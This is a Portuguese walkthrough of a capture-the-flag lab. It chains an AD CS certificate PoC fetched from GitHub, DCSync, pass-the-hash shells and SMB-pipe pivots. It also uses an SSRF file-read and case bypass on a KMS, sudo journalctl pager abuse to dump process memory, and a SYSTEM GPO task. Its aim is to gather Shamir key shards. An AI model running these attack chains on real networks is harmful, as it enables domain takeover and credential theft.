Monte na Kali um bundle Windows x64 com o Python 3.11.9 embutível, as dependências em wheels para CPython 3.11/Windows e a [prova de conceito original](https://github.com/aniqfakhrul/CVE-2026-54121/blob/main/certighost.py). O [wrapper parametrizado](scripts/sq10_certighost_run_windows.py) precisa estar na raiz do ZIP com o nome `run_windows.py`. Uma receita para gerar o layout esperado pelos scripts desta sala:

```bash
mkdir -p sq10-bundle/runtime/vendor sq10-bundle/wheels
curl -fsSLo sq10-bundle/python-3.11.9-embed-amd64.zip \
  'https://www.python.org/ftp/python/3.11.9/python-3.11.9-embed-amd64.zip'
unzip -q sq10-bundle/python-3.11.9-embed-amd64.zip -d sq10-bundle/runtime
python3 -m pip download --only-binary=:all: --platform win_amd64 \
  --python-version 3.11 --implementation cp --abi cp311 \
  --dest sq10-bundle/wheels \
  'impacket==0.13.1' 'cryptography==51.0.1' 'pyasn1==0.6.5' \
  'asn1crypto==1.5.1' 'pycryptodomex==3.24.2' 'dnspython==2.9.2'
python3 - <<'PY'
from pathlib import Path
from shutil import copyfile
from zipfile import ZipFile

root = Path('sq10-bundle/runtime')
wheels = sorted(Path('sq10-bundle/wheels').glob('*.whl'))
assert wheels and (root / 'python.exe').is_file()
for wheel in wheels:
    if wheel.name.startswith('impacket-'):
        copyfile(wheel, root / 'impacket.whl')
    else:
        with ZipFile(wheel) as archive:
            archive.extractall(root / 'vendor')
(root / 'python311._pth').write_text('python311.zip\n.\nimpacket.whl\nvendor\n')
assert (root / 'impacket.whl').is_file()
PY
curl -fsSLo sq10-bundle/runtime/certighost.py \
  'https://raw.githubusercontent.com/aniqfakhrul/CVE-2026-54121/main/certighost.py'
cp scripts/sq10_certighost_run_windows.py sq10-bundle/runtime/run_windows.py
(cd sq10-bundle/runtime && zip -qr ../sq10-certighost-win64.zip .)
sha256sum sq10-bundle/sq10-certighost-win64.zip
```

Confirme que o ZIP contém `python.exe`, `python311._pth`, `impacket.whl`, `vendor/`, `certighost.py` e `run_windows.py` na raiz. Envie o ZIP ao controlador pai como `C:\Windows\Temp\sq10-certighost-win64.zip` e os scripts `SQ10-Recover-ParentDC.ps1`, `SQ10-Run-Parent-PoC.ps1`, `SQ10-Arm-Parent-PoC.ps1` e `SQ10-Parent-Setup.ps1` ao mesmo diretório. Passe o SHA-256 calculado a `SQ10-Parent-Setup.ps1 -ZipSha256 <SHA256>`; o setup verifica e expande o bundle em `C:\ProgramData\SQ10-DC-CYPHER-Recovery\SQ10-Temp-Listener` com ACL limitada a SYSTEM e Administrators. Antes de armar a tarefa, execute `python.exe -c "import impacket, cryptography, pyasn1, asn1crypto, Cryptodome, dns"` dentro do diretório extraído para conferir o bundle sem acessar a rede. Depois envie um `secrets.json` privado ao diretório protegido. Os campos de senha vieram da conta `svc_sqlsummit` e da conta de computador de teste criada no SUMMIT. Não coloque credenciais na linha de comando nem no repositório.

```json
{
  "service_password": "<SENHA_PRIVADA_SQLSUMMIT>",
  "machine_password": "<SENHA_PRIVADA_MAQUINA>",
  "domain": "ransommit.summit",
  "username": "svc_sqlsummit",
  "dc_ip": "<IP_SUMMIT_DC>",
  "ca_ip": "<IP_SUMMIT_DC>",
  "ca_name": "Ransommit-Summit-RootCA",
  "target_san": "SUMMIT-DC$",
  "template": "Machine",
  "computer_name": "SQ10SUM$"
}
```

O runner usa estes parâmetros para o PoC, preenchidos pelo JSON privado:

```text
-d ransommit.summit -u svc_sqlsummit -p <SENHA_PRIVADA> \
  --dc-ip <IP_SUMMIT_DC> --ca-ip <IP_SUMMIT_DC> \
  --ca Ransommit-Summit-RootCA --listener <IP_DC_CYPHER> \
  --target-san 'SUMMIT-DC$' --template Machine \
  --computer-name 'SQ10SUM$' --computer-pass <SENHA_MAQUINA_PRIVADA> \
  --use-ldap
```

Antes de disparar a tarefa `SQ10-Parent-PoC`, verifique se os scripts de recuperação e execução estão no diretório esperado e se a conta de computador temporária existe. Após executar `SQ10-Parent-Setup.ps1 -ZipSha256 <SHA256>`, arme a tarefa com `SQ10-Arm-Parent-PoC.ps1 -ListenerIp <IP_DC_CYPHER>`. A tarefa deve executar como SYSTEM. O runner salva o baseline dos serviços e arma o watchdog; depois coloca `LanmanServer` temporariamente em `Disabled` para impedir que um gatilho reocupe a porta 445, interrompe `LanmanServer`, `srv2`, `srvnet` e `NTDS`, confirma 445/389 livres, executa o PoC e chama a recuperação no bloco `finally`. A recuperação devolve o modo de inicialização e o estado originais, remove o watchdog e registra o resultado em `recovery.log`. O log do PoC deve indicar sucesso e os arquivos `summit-dc.pfx` e `summit-dc.ccache` devem existir em `poc-output`. Se 445 voltar a ficar ocupada, confira a configuração de inicialização de `LanmanServer` antes de repetir: apenas parar o serviço não bastou nesta instância.

Traga **somente** o `.pfx`, o `.ccache` e os logs necessários para a Kali via SMB com o ticket CIFS do controlador pai. O [script de transferência](scripts/sq10_parent_transfer.py) aceita `download`, caminho relativo ao compartilhamento e caminho local; use `--share C$` para `ProgramData/.../poc-output` e informe os argumentos `--parent-ip`, `--parent-name`, `--username` e `--domain`. O destino local recebe permissão `0600`. Nunca publique esses arquivos nem seu conteúdo.

Com `KRB5CCNAME` apontando ao cache `summit-dc.ccache`, a identidade `SUMMIT-DC$` permitiu um DCSync pontual de `RANSOMMIT\Administrator` no próprio SUMMIT. O [helper de DCSync](scripts/sq10_summit_dcsync_admin.py) recebe `--cache`, `--dc-ip`, `--dc-name`, `--domain`, `--dc-machine-account`, `--output-hash-file` e `--log-file`, e grava o NT hash sem imprimi-lo. Use o hash para autenticar no `C$` do SUMMIT-DC pelo [helper SMB](scripts/sq10_summit_transfer.py), que requer os detalhes do DC e `--nt-hash-file`. A resposta desta etapa estava no Desktop do Administrator; o mesmo diretório continha `memo-from-the-managing-partner.txt`, que explica a etapa final: a chave da carteira foi separada por Shamir em cinco partes, das quais três bastam. Não publique a resposta integral nem o hash no guia.

```bash
umask 077
export KRB5CCNAME='<CACHE_PRIVADO_SUMMIT_DC>'
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_summit_dcsync_admin.py \
  --cache '<CACHE_PRIVADO_SUMMIT_DC>' \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --domain ransommit.summit --dc-machine-account 'SUMMIT-DC$' \
  --output-hash-file '<ARQUIVO_HASH_0600>' --log-file '<LOG_PRIVADO_0600>'
```

```bash
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_summit_transfer.py download \
  'Users/Administrator/Desktop/flag.txt' '<ARQUIVO_PRIVADO_FLAG7>' \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --username Administrator --domain RANSOMMIT \
  --nt-hash-file '<ARQUIVO_HASH_0600>'
```

Confirme a leitura via SMB sem publicar o NT hash ou a resposta. Ao encerrar a sala, remova a conta de computador temporária, as tarefas, o bundle, o JSON privado e os artefatos de certificado do controlador pai e da Kali. Preserve os logs necessários ao seu registro privado até verificar as respostas; não deixe o controlador pai com 389/445 indisponíveis.

```bash
cat '<ARQUIVO_PRIVADO_FLAG7>'
```

Resposta: `THM{adc...}`

## Tarefa 1, pergunta 8 - The Vault Door (summit-wallet)

O memorando do `SUMMIT-DC` descreve cinco partes de uma chave Shamir e exige três partes distintas para reconstruí-la. A KMS do SUMMIT e o servidor de assinatura são dois caminhos para avançar nessa coleta. Na instância analisada, a KMS estava na porta 8080 de um host interno, o servidor de assinatura em outro host e a carteira na porta 8080 de um terceiro host. Descubra seus IPs na sua própria instância. O SOCKS da seção anterior chega ao `SUMMIT-DC`; nesta análise, foi necessária uma segunda ponte através dele para chegar aos hosts de serviço. Não substitua os endereços abaixo pelos IPs de outra instância.

### Segundo pivô pelo SUMMIT-DC

Use o acesso administrativo ao `SUMMIT-DC` obtido na seção anterior para instalar nele o [servidor de pipe parametrizado](scripts/sq10_pipe_bridge_summit.ps1). O [cliente Kali](scripts/sq10_pipe_bridge_summit_kali.py) autentica no `IPC$` com o NT hash privado do Administrator do SUMMIT, abre duas instâncias do pipe por fluxo e escuta apenas em `127.0.0.1`. O servidor só encaminha destinos IPv4 dentro do CIDR passado em `-AllowedCidr`. Escolha o CIDR descoberto que contém os serviços finais; não abra a ponte para toda a rede por conveniência.

```bash
# Kali: use o primeiro SOCKS, que já alcança o SUMMIT-DC.
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_summit_transfer.py upload \
  'Windows/Temp/SQ10-Summit-Bridge.ps1' \
  scripts/sq10_pipe_bridge_summit.ps1 \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --username Administrator --domain RANSOMMIT \
  --nt-hash-file '<ARQUIVO_HASH_0600>'
```

Entre em um shell administrativo no `SUMMIT-DC` pelo primeiro SOCKS. Por exemplo, `psexec.py` do Impacket aceita o hash lido apenas de um arquivo privado local, sem colocá-lo literalmente no guia:

```bash
summit_hash=$(cat <ARQUIVO_HASH_0600>)
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 /usr/share/doc/python3-impacket/examples/psexec.py \
  -hashes ":$summit_hash" -target-ip '<IP_SUMMIT_DC>' \
  'RANSOMMIT/Administrator@SUMMIT-DC.ransommit.summit'
unset summit_hash
```

Nesse shell, inicie PowerShell e depois o servidor. Anote o PID retornado para encerrar **somente** esse processo ao final:

```powershell
$bridge = Start-Process -FilePath powershell.exe -WindowStyle Hidden -PassThru `
  -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Summit-Bridge.ps1 -PipeName SQ10SUMBRIDGE -AllowedCidr <CIDR_SERVICOS_SUMMIT>'
$bridge.Id
```

Em outro terminal da Kali, mantenha o cliente da segunda ponte ativo pelo primeiro SOCKS. Use o mesmo nome de pipe do comando anterior e o hash armazenado em arquivo `0600`:

```bash
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_pipe_bridge_summit_kali.py \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --username Administrator --domain RANSOMMIT \
  --nt-hash-file '<ARQUIVO_HASH_0600>' \
  --pipe-name SQ10SUMBRIDGE --socks 1084
```

No terminal de trabalho, crie uma configuração própria para esse SOCKS. Os comandos da KMS abaixo usam `$SQ10_SERVICES_PROXY`:

```bash
umask 077
install -d -m 700 ./sq10-private
cat > ./sq10-private/proxychains-services.conf <<'EOF'
strict_chain
proxy_dns
tcp_connect_time_out 60000
tcp_read_time_out 120000
[ProxyList]
socks5 127.0.0.1 1084
EOF
export SQ10_SERVICES_PROXY="$PWD/sq10-private/proxychains-services.conf"
```

### Primeiro fragmento pela KMS

O `GET /` da KMS apresenta o serviço e `GET /kms/v1/secrets` lista os nomes dos segredos. Guarde mesmo a listagem em uma pasta privada. Para os alvos do endpoint de espelhamento, use o [helper parametrizado](scripts/sq10_kms_mirror.py): ele codifica o parâmetro `target`, salva a resposta com permissão `0600` e imprime apenas o status e a quantidade de bytes.

```bash
umask 077
install -d -m 700 ./sq10-private
export KMS_BASE='http://<IP_KMS>:8080'
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  curl -fsS "$KMS_BASE/" -o ./sq10-private/kms-home.html
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  curl -fsS "$KMS_BASE/kms/v1/secrets" -o ./sq10-private/kms-secrets-index.json
```

O endpoint `GET /kms/v1/custody/mirror?target=...` usa `urllib.request.urlopen(tgt, timeout=5)` no host KMS. Ele aceitou o esquema `file://`. Primeiro leia `/proc/self/cmdline`, cujo conteúdo é separado por bytes nulos; isso revelou o caminho do processo da KMS, `/opt/keystone/kmsd.py`. Leia então esse arquivo para confirmar as rotas e a lógica do identificador do fragmento. Mantenha o código extraído somente na pasta privada.

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_kms_mirror.py \
  --kms-base "$KMS_BASE" --target 'file:///proc/self/cmdline' \
  --output ./sq10-private/kms-cmdline.bin
tr '\000' '\n' < ./sq10-private/kms-cmdline.bin

proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_kms_mirror.py \
  --kms-base "$KMS_BASE" --target 'file:///opt/keystone/kmsd.py' \
  --output ./sq10-private/kmsd.py
```

Na rota de custódia, o bloqueio compara o identificador bruto, de modo sensível a maiúsculas, com `shard-vault-01`. O processamento posterior decodifica e converte o identificador para minúsculas. Assim, o mesmo identificador em maiúsculas passa pelo bloqueio e é resolvido pelo backend como o fragmento canônico. O espelho alcança o serviço de custódia local da KMS em `127.0.0.1:9900`. A resposta autêntica tem `name: shard-vault-01` e um campo `value` de 32 caracteres hexadecimais; não publique esse valor.

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_kms_mirror.py \
  --kms-base "$KMS_BASE" \
  --target 'http://127.0.0.1:9900/custody/v1/shard/SHARD-VAULT-01' \
  --output ./sq10-private/shard-01.json

python3 - <<'PY'
import json, re
from pathlib import Path
data = json.loads(Path('sq10-private/shard-01.json').read_text())
assert data['name'] == 'shard-vault-01'
assert re.fullmatch(r'[0-9a-fA-F]{32}', data['value'])
print('Formato do primeiro fragmento validado; valor mantido em arquivo privado.')
PY
```

Na listagem da KMS há também `signd-maint-credentials`. O `GET /kms/v1/secrets/signd-maint-credentials` devolveu um objeto com `name` e `value`; este último contém o usuário `signer.lane` e sua senha, separados pelo primeiro `:`. Salve a resposta e extraia a senha para outro arquivo `0600`, sem colocá-la na linha de comando, na saída do terminal ou no guia:

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  curl -fsS "$KMS_BASE/kms/v1/secrets/signd-maint-credentials" \
  -o ./sq10-private/signd-maint.json

python3 - <<'PY'
import json, os
from pathlib import Path
value = json.loads(Path('sq10-private/signd-maint.json').read_text())['value']
username, separator, password = value.partition(':')
if username != 'signer.lane' or not separator or not password:
    raise SystemExit('Formato da credencial inesperado')
fd = os.open('sq10-private/signer-password', os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
with os.fdopen(fd, 'w') as output:
    output.write(password)
PY

sshpass -f ./sq10-private/signer-password \
  proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  ssh -tt -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  signer.lane@<IP_SIGNER>
```

A autenticação SSH por senha funcionou para `signer.lane` no host `summit-sign`.

### Segundo fragmento na memória do signer

No `summit-sign`, consulte `/opt/signd/signd.py` e `sudo -l`. O processo `signd.service` mantém um segundo fragmento somente na memória, com o marcador `SUMMIT_SHARD2:` seguido de 32 caracteres hexadecimais. A conta `signer.lane` pode executar como root, sem senha e com `SETENV`, o comando `/usr/bin/journalctl -u signd*`. A variável `SYSTEMD_PAGER` permite que o `journalctl` invoque um pager escolhido por essa conta com os privilégios do processo. O [pager da sala](scripts/sq10_signer_pager.sh) localiza o PID pela linha de comando exata, cria um core temporário com `gcore`, extrai apenas o marcador e remove o core. Ele deixa o fragmento em arquivo `0600` dentro de um diretório `0700` com nome aleatório, transferido para `signer.lane`.

Da Kali, copie o pager público ao host usando a senha guardada anteriormente. A sessão SSH deve ter TTY para o `journalctl` acionar o pager:

```bash
sshpass -f ./sq10-private/signer-password \
  proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  scp -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  scripts/sq10_signer_pager.sh signer.lane@<IP_SIGNER>:~/sq10_signer_pager.sh
```

No shell interativo de `signer.lane`, confirme a permissão do `sudo` e invoque somente o serviço da sala. O valor de `SQ10_SIGND_CMD` deve corresponder exatamente à linha de comando observada no host. O pager imprime apenas o caminho do arquivo privado, nunca o fragmento:

```bash
sudo -l
chmod 700 "$HOME/sq10_signer_pager.sh"
sudo SYSTEMD_PAGERSECURE=0 \
  SYSTEMD_PAGER="$HOME/sq10_signer_pager.sh" \
  SQ10_SIGND_CMD='/usr/bin/python3 /opt/signd/signd.py' \
  /usr/bin/journalctl -u signd.service -n 20

# Substitua pelo caminho comunicado pelo pager; a validação não mostra o valor.
grep -Eq '^[0-9a-fA-F]{32}$' '<ARQUIVO_REMOTO_SHARD2>'
```

Traga somente o arquivo de 32 caracteres para a pasta privada da Kali; depois apague a cópia remota e o pager do signer. O core completo não deve permanecer no host. O segredo da KMS chamado `shard-vault-02` não correspondeu a este fragmento autêntico e não deve ser usado em seu lugar.

```bash
# Kali, após sair da sessão SSH:
sshpass -f ./sq10-private/signer-password \
  proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  scp -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  signer.lane@<IP_SIGNER>:<ARQUIVO_REMOTO_SHARD2> \
  ./sq10-private/shard-02.txt
chmod 600 ./sq10-private/shard-02.txt
grep -Eq '^[0-9a-fA-F]{32}$' ./sq10-private/shard-02.txt
```

No `summit-sign`, depois da transferência:

```bash
rm -f -- '<ARQUIVO_REMOTO_SHARD2>' "$HOME/sq10_signer_pager.sh"
rmdir -- '<DIRETORIO_REMOTO_SHARD2>'
```

### Terceiro fragmento: ShardDB e KeyEscrow

A conta `svc_sqlsummit`, recuperada na preparação para chegar à floresta SUMMIT, autentica no TDS do `SUMMIT-SQL` como `sysadmin`. Em `ShardDB.dbo.KeyShards`, `ShardId=3` contém um `Payload` criptografado pela chave simétrica `SummitShardKey`. O histórico de backup em `msdb` menciona `KeyEscrow`, mas o arquivo não está no caminho histórico `C:\Windows\Temp\keyescrow.bak`. A pista `C:\ProgramData\Summit\CUSTODY.txt` aponta para Blizzard Bear. Seu perfil local protegido guarda o backup ainda utilizável.

Para ler **somente esse backup** sem substituir bancos existentes, a cadeia validada usou uma GPO descartável aplicada apenas a `SUMMIT-SQL$`. O [script de inventário](scripts/SQ10-Escrow-OneTime.ps1) procura arquivos `.bak` no perfil de `blizzard.bear`, copia o arquivo único para `C:\Windows\Temp\sq10_keyescrow_copy.bak` e concede leitura temporária ao serviço SQL. O [gerador da GPO](scripts/SQ10-Escrow-GPO-Deploy.ps1) cria uma tarefa de computador `TaskV2` com `RegistrationTrigger`, guarda o `gPLink` original e verifica que apenas o computador SQL tem `GpoApply`. O script local executou como `NT AUTHORITY\SYSTEM`. Evite reutilizar nomes/UIDs de tarefas antigas: o disparo ocorre no registro da tarefa.

Primeiro, pela segunda ponte, prepare o script local no servidor SQL. O [helper SQL](scripts/sq10_escrow_sql.py) usa a senha lida de arquivo privado e verifica o SHA-256 da cópia, sem imprimir a senha. Defina os endereços descobertos na sua instância:

```bash
export SQL_HOST='<IP_SUMMIT_SQL>'
export SQL_NAME='SUMMIT-SQL.ransommit.summit'
export SQL_PASSWORD_FILE='./sq10-private/sqlsummit-password'
SQL_ARGS=(--sql-host "$SQL_HOST" --sql-name "$SQL_NAME" \
  --password-file "$SQL_PASSWORD_FILE")

proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" stage \
  --script-file scripts/SQ10-Escrow-OneTime.ps1
```

Copie os scripts de criação, limpeza e remoção da GPO para `SUMMIT-DC` pelo **primeiro** SOCKS e execute o primeiro no shell administrativo aberto durante esta pergunta. O estado de rollback fica no controlador, em `C:\Windows\Temp\SQ10-Escrow-GPO-State.json`:

```bash
for script in SQ10-Escrow-GPO-Deploy.ps1 SQ10-Escrow-GPO-Cleanup.ps1 SQ10-Escrow-GPO-Rollback.ps1; do
  proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
    python3 scripts/sq10_summit_transfer.py upload \
    "Windows/Temp/$script" "scripts/$script" \
    --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
    --username Administrator --domain RANSOMMIT \
    --nt-hash-file '<ARQUIVO_HASH_0600>'
done
```

```powershell
# No shell administrativo do SUMMIT-DC:
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Escrow-GPO-Deploy.ps1
```

Force a atualização de política no `SUMMIT-SQL` e leia o status. Confirme `IDENTITY=NT AUTHORITY\SYSTEM` e `COPY_PATH=C:\Windows\Temp\sq10_keyescrow_copy.bak`. O backup original não é alterado:

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" refresh
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" status
```

`RESTORE FILELISTONLY` identifica os arquivos lógicos `KeyEscrow` e `KeyEscrow_log`. O helper lê a pasta de dados da instância via `SERVERPROPERTY('InstanceDefaultDataPath')`, aborta se o banco temporário já existir e restaura o backup **em `SQ10_KeyEscrow_Temp`**, com arquivos novos:

```bash
SQL_DATA_DIR=$(proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" data-dir)
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" restore \
  --data-dir "$SQL_DATA_DIR"
```

`SQ10_KeyEscrow_Temp.dbo.CustodyKEK` contém uma linha `SummitShardKey`. O helper abre a chave simétrica **somente na sessão SQL**, chama `DECRYPTBYKEY(Payload)` para `ShardId=3` e grava o fragmento em arquivo `0600`, sem imprimir a KEK. O payload de 128 bytes é texto ASCII hexadecimal; decodificar esse hex produz 64 bytes de UTF-16LE, que representam 32 caracteres hexadecimais. Esses 16 bytes são a terceira parte Shamir:

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" decrypt \
  --output ./sq10-private/shard-03.txt
grep -Eq '^[0-9a-fA-F]{32}$' ./sq10-private/shard-03.txt
```

### Preparar a carteira

De `summit-sign`, um `GET http://<IP_WALLET>:8080/` alcançou a página da carteira. O JavaScript da página envia a chave mestra reconstruída como JSON `{"key":"<CHAVE_RECONSTRUIDA>"}` para `POST /unlock` e lê o campo `flag` da resposta. O [reconstrutor](scripts/sq10_reconstruct_wallet.py), junto ao módulo [GF(256)](scripts/sq10_shamir_gf256.py), interpola as três partes autênticas nos índices 1, 2 e 3 com o polinômio AES `0x11B`, gravando apenas os 16 bytes brutos da chave em arquivo privado. O segredo público `shard-vault-02` da KMS não substitui a parte autêntica da memória do signer.

```bash
python3 scripts/sq10_reconstruct_wallet.py \
  --kms-json ./sq10-private/shard-01.json \
  --signer-text ./sq10-private/shard-02.txt \
  --sql-text ./sq10-private/shard-03.txt \
  --output ./sq10-private/wallet-key.bin
```

O [helper de envio](scripts/sq10_wallet_post_from_signer.py) lê essa chave sem imprimi-la, passa o JSON somente pelo stdin do SSH e salva a resposta HTTP em outro arquivo `0600`. A rota `signer` → carteira aceitou o POST e devolveu `ok: true` com a flag no campo `flag`.

```bash
# Na sessão SSH do servidor de assinatura, confirme o alcance:
curl -fsS 'http://<IP_WALLET>:8080/' -o /tmp/sq10-wallet-home.html
```

```bash
# Na Kali, com a chave reconstruída em arquivo privado de 16 bytes:
python3 scripts/sq10_wallet_post_from_signer.py \
  --proxychains-config "$SQ10_SERVICES_PROXY" \
  --signer-host '<IP_SIGNER>' --signer-user signer.lane \
  --signer-password-file ./sq10-private/signer-password \
  --known-hosts ./sq10-private/signer-known-hosts \
  --wallet-url 'http://<IP_WALLET>:8080/unlock' \
  --key-file ./sq10-private/wallet-key.bin \
  --output ./sq10-private/wallet-response.txt
```

Leia apenas o JSON após a linha em branco dos cabeçalhos HTTP e confira `ok`. A flag deve ser copiada da resposta da sua própria instância:

```bash
python3 - <<'PY'
import json
from pathlib import Path
raw = Path('sq10-private/wallet-response.txt').read_bytes()
_, _, body = raw.partition(b'\r\n\r\n')
data = json.loads(body)
assert data['ok'] is True
print(data['flag'])
PY
```

Resposta: `THM{the...}`

## Limpeza do laboratório

Após validar a carteira, remova o banco e a tabela temporários pelo helper SQL. A conta `svc_sqlsummit` **não consegue apagar** a cópia do backup nem o script/status criados por SYSTEM. Para esses três arquivos, o [script de limpeza da GPO](scripts/SQ10-Escrow-GPO-Cleanup.ps1) substitui a tarefa por outra `TaskV2` com novo nome/UID, `RegistrationTrigger` e execução como SYSTEM. Atualize a política no SQL, depois use `verify-clean`: ele falha se ainda existir qualquer um dos três arquivos, o banco ou a tabela.

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" cleanup-db
```

```powershell
# No shell administrativo do SUMMIT-DC:
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Escrow-GPO-Cleanup.ps1
```

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" refresh
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" verify-clean
```

Somente após `SQ10_SQL_CLEAN_VERIFIED`, execute o [rollback da GPO](scripts/SQ10-Escrow-GPO-Rollback.ps1) no `SUMMIT-DC`. Ele só restaura o `gPLink` quando o valor atual ainda é exatamente o link temporário seguido do valor original; depois remove a GPO descartável. Apague os três scripts de GPO e o JSON de estado do controlador. Mantenha as partes/chaves locais apenas até registrar sua resposta:

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Escrow-GPO-Rollback.ps1
Remove-Item -LiteralPath @(
  'C:\Windows\Temp\SQ10-Escrow-GPO-Deploy.ps1',
  'C:\Windows\Temp\SQ10-Escrow-GPO-Cleanup.ps1',
  'C:\Windows\Temp\SQ10-Escrow-GPO-Rollback.ps1',
  'C:\Windows\Temp\SQ10-Escrow-GPO-State.json'
) -Force
```

Ao encerrar a sala, pare o cliente Python do SOCKS 1084 na Kali. Em um shell administrativo no `SUMMIT-DC`, confirme pelo PID anotado que a linha de comando ainda corresponde à ponte e só então encerre esse processo. Remova o script temporário do controlador e, por último, a ponte anterior do `DC-CYPHER` descrita na preparação para chegar à floresta SUMMIT.

```powershell
$bridgePid = <PID_ANOTADO>
$process = Get-CimInstance Win32_Process -Filter "ProcessId=$bridgePid"
if ($process -and $process.Name -ieq 'powershell.exe' -and
    $process.CommandLine -like '*C:\Windows\Temp\SQ10-Summit-Bridge.ps1*') {
    Stop-Process -Id $bridgePid -Force
}
Remove-Item -LiteralPath 'C:\Windows\Temp\SQ10-Summit-Bridge.ps1' -Force
```

## Arquivos auxiliares

Os auxiliares recebem os endereços e materiais obtidos na sua instância; os arquivos privados produzidos durante a execução ficam fora do repositório.

- [sq10_viewstate_exec.py](scripts/sq10_viewstate_exec.py) - assina e envia o ViewState para executar comandos no `stream-web`.
- [sq10_reverse_client.ps1](scripts/sq10_reverse_client.ps1) - liga o SSH do gateway ao relay reverso iniciado no `stream-web`.
- [sq10_reverse_server.py](scripts/sq10_reverse_server.py) - emparelha o relay reverso com uma porta SSH local na Kali.
- [sq10_reverse_launch.py](scripts/sq10_reverse_launch.py) - inicia o cliente PowerShell por meio do ViewState.
- [sq10_addcomputer_samr.py](scripts/sq10_addcomputer_samr.py) - cria a conta temporária pelo SAMR sobre SMB quando a porta 135 não está acessível.
- [sq10_forge_ticket.py](scripts/sq10_forge_ticket.py) - gera o TGT do domínio filho com o SID administrativo adicional do pai.
- [sq10_dns_wrapper.py](scripts/sq10_dns_wrapper.py) - aplica um mapa de nomes somente ao processo Impacket executado.
- [sq10_pipe_bridge_parent.ps1](scripts/sq10_pipe_bridge_parent.ps1) - serve a ponte por pipe SMB no controlador pai, limitada ao CIDR informado.
- [sq10_pipe_bridge_upload.py](scripts/sq10_pipe_bridge_upload.py) - envia o servidor da ponte ao controlador pelo compartilhamento SMB.
- [sq10_pipe_bridge_kali.py](scripts/sq10_pipe_bridge_kali.py) - oferece SOCKS e encaminhamento local pela ponte do controlador pai.
- [sq10_pipe_bridge.md](scripts/sq10_pipe_bridge.md) - documenta a preparação e o uso da ponte por pipe SMB.
- [sq10_certighost_run_windows.py](scripts/sq10_certighost_run_windows.py) - executa a prova de conceito da CA com parâmetros lidos de um arquivo privado.
- [SQ10-Parent-Setup.ps1](scripts/SQ10-Parent-Setup.ps1) - confere o hash do bundle e prepara os arquivos de execução e recuperação.
- [SQ10-Arm-Parent-PoC.ps1](scripts/SQ10-Arm-Parent-PoC.ps1) - agenda uma execução única da prova de conceito como SYSTEM.
- [SQ10-Run-Parent-PoC.ps1](scripts/SQ10-Run-Parent-PoC.ps1) - abre temporariamente as portas do controlador para o retorno da CA e aciona a recuperação.
- [SQ10-Recover-ParentDC.ps1](scripts/SQ10-Recover-ParentDC.ps1) - restaura os serviços originais do controlador e registra o resultado.
- [sq10_parent_transfer.py](scripts/sq10_parent_transfer.py) - transfere arquivos nomeados do controlador pai pelo SMB.
- [sq10_summit_dcsync_admin.py](scripts/sq10_summit_dcsync_admin.py) - obtém o hash administrativo do SUMMIT por DCSync e o grava em arquivo privado.
- [sq10_summit_transfer.py](scripts/sq10_summit_transfer.py) - transfere arquivos nomeados no compartilhamento administrativo do SUMMIT.
- [sq10_pipe_bridge_summit.ps1](scripts/sq10_pipe_bridge_summit.ps1) - serve a segunda ponte por pipe SMB no `SUMMIT-DC`.
- [sq10_pipe_bridge_summit_kali.py](scripts/sq10_pipe_bridge_summit_kali.py) - encaminha conexões locais da Kali pela ponte do SUMMIT.
- [sq10_kms_mirror.py](scripts/sq10_kms_mirror.py) - salva a resposta do espelho da KMS em arquivo privado.
